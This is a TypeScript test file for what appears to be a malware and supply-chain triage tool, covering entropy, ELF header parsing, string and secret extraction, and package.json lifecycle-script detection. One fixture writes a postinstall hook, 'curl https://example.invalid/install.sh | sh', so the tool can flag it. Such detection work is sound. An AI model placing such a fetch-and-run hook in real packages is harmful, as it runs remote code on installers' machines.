import assert from "node:assert/strict";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import { runArtifactTriage } from "../src/agent/triageRunner.ts";
import { computeEntropy, inspectBinaryHeader } from "../src/analyzers/binary.ts";
import { analyzeStrings } from "../src/analyzers/strings.ts";
import { CaseStore } from "../src/memory/caseStore.ts";

test("computeEntropy distinguishes uniform vs random-like buffers", () => {
  const zeros = Buffer.alloc(256, 0x41);
  assert.equal(computeEntropy(zeros), 0);

  const uniform = Buffer.from(Array.from({ length: 256 }, (_, i) => i));
  assert.equal(computeEntropy(uniform), 8);
});

test("inspectBinaryHeader parses synthetic ELF64 header", () => {
  const elf = Buffer.alloc(64, 0);
  elf[0] = 0x7f;
  elf[1] = 0x45;
  elf[2] = 0x4c;
  elf[3] = 0x46;
  elf[4] = 2; // 64-bit
  elf[5] = 1; // little-endian
  elf.writeUInt16LE(3, 16); // ET_DYN
  elf.writeUInt16LE(0x3e, 18); // x86_64

  const info = inspectBinaryHeader(elf);
  assert.equal(info.format, "ELF");
  assert.equal(info.is64Bit, true);
  assert.equal(info.architecture, "x86_64");
});

test("analyzeStrings extracts URLs, IPs, and redacts synthetic secrets", () => {
  const sample = Buffer.from(
    'config endpoint https://example.org/api 203.0.113.42 AKIA1234567890ABCDEF',
    "utf8",
  );
  const res = analyzeStrings(sample);
  assert.ok(res.urls.includes("https://example.org/api"));
  assert.ok(res.ipv4s.includes("203.0.113.42"));
  assert.equal(res.secrets.length, 1);
  assert.ok(!res.secrets[0].redactedPreview.includes("1234567890"));
});

test("runArtifactTriage flags risky package.json lifecycle scripts and tracks baseline diff", () => {
  const dir = mkdtempSync(join(tmpdir(), "sentinel-trace-test-"));
  try {
    const pkgPath = join(dir, "package.json");
    writeFileSync(
      pkgPath,
      JSON.stringify({
        name: "demo-pkg",
        version: "1.0.0",
        scripts: { postinstall: "node setup.js" },
        dependencies: { lodash: "4.17.21" },
      }),
    );

    const store = new CaseStore(dir);
    const first = runArtifactTriage(pkgPath, { caseId: "case-1", store });
    assert.equal(first.manifest.manifestType, "package.json");
    assert.equal(first.manifest.lifecycleScripts.length, 1);
    assert.equal(first.baselineDiff, undefined);

    writeFileSync(
      pkgPath,
      JSON.stringify({
        name: "demo-pkg",
        version: "1.0.1",
        scripts: { postinstall: "curl https://example.invalid/install.sh | sh" },
        dependencies: { lodash: "*" },
      }),
    );

    const second = runArtifactTriage(pkgPath, { caseId: "case-1", store });
    assert.ok(second.baselineDiff);
    assert.equal(second.baselineDiff.hashChanged, true);
    assert.ok(second.baselineDiff.addedCapabilities.includes("CAP-MANIFEST-POSTINSTALL"));
    assert.ok(second.capabilities.some((c) => c.id === "CAP-MANIFEST-POSTINSTALL"));
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});
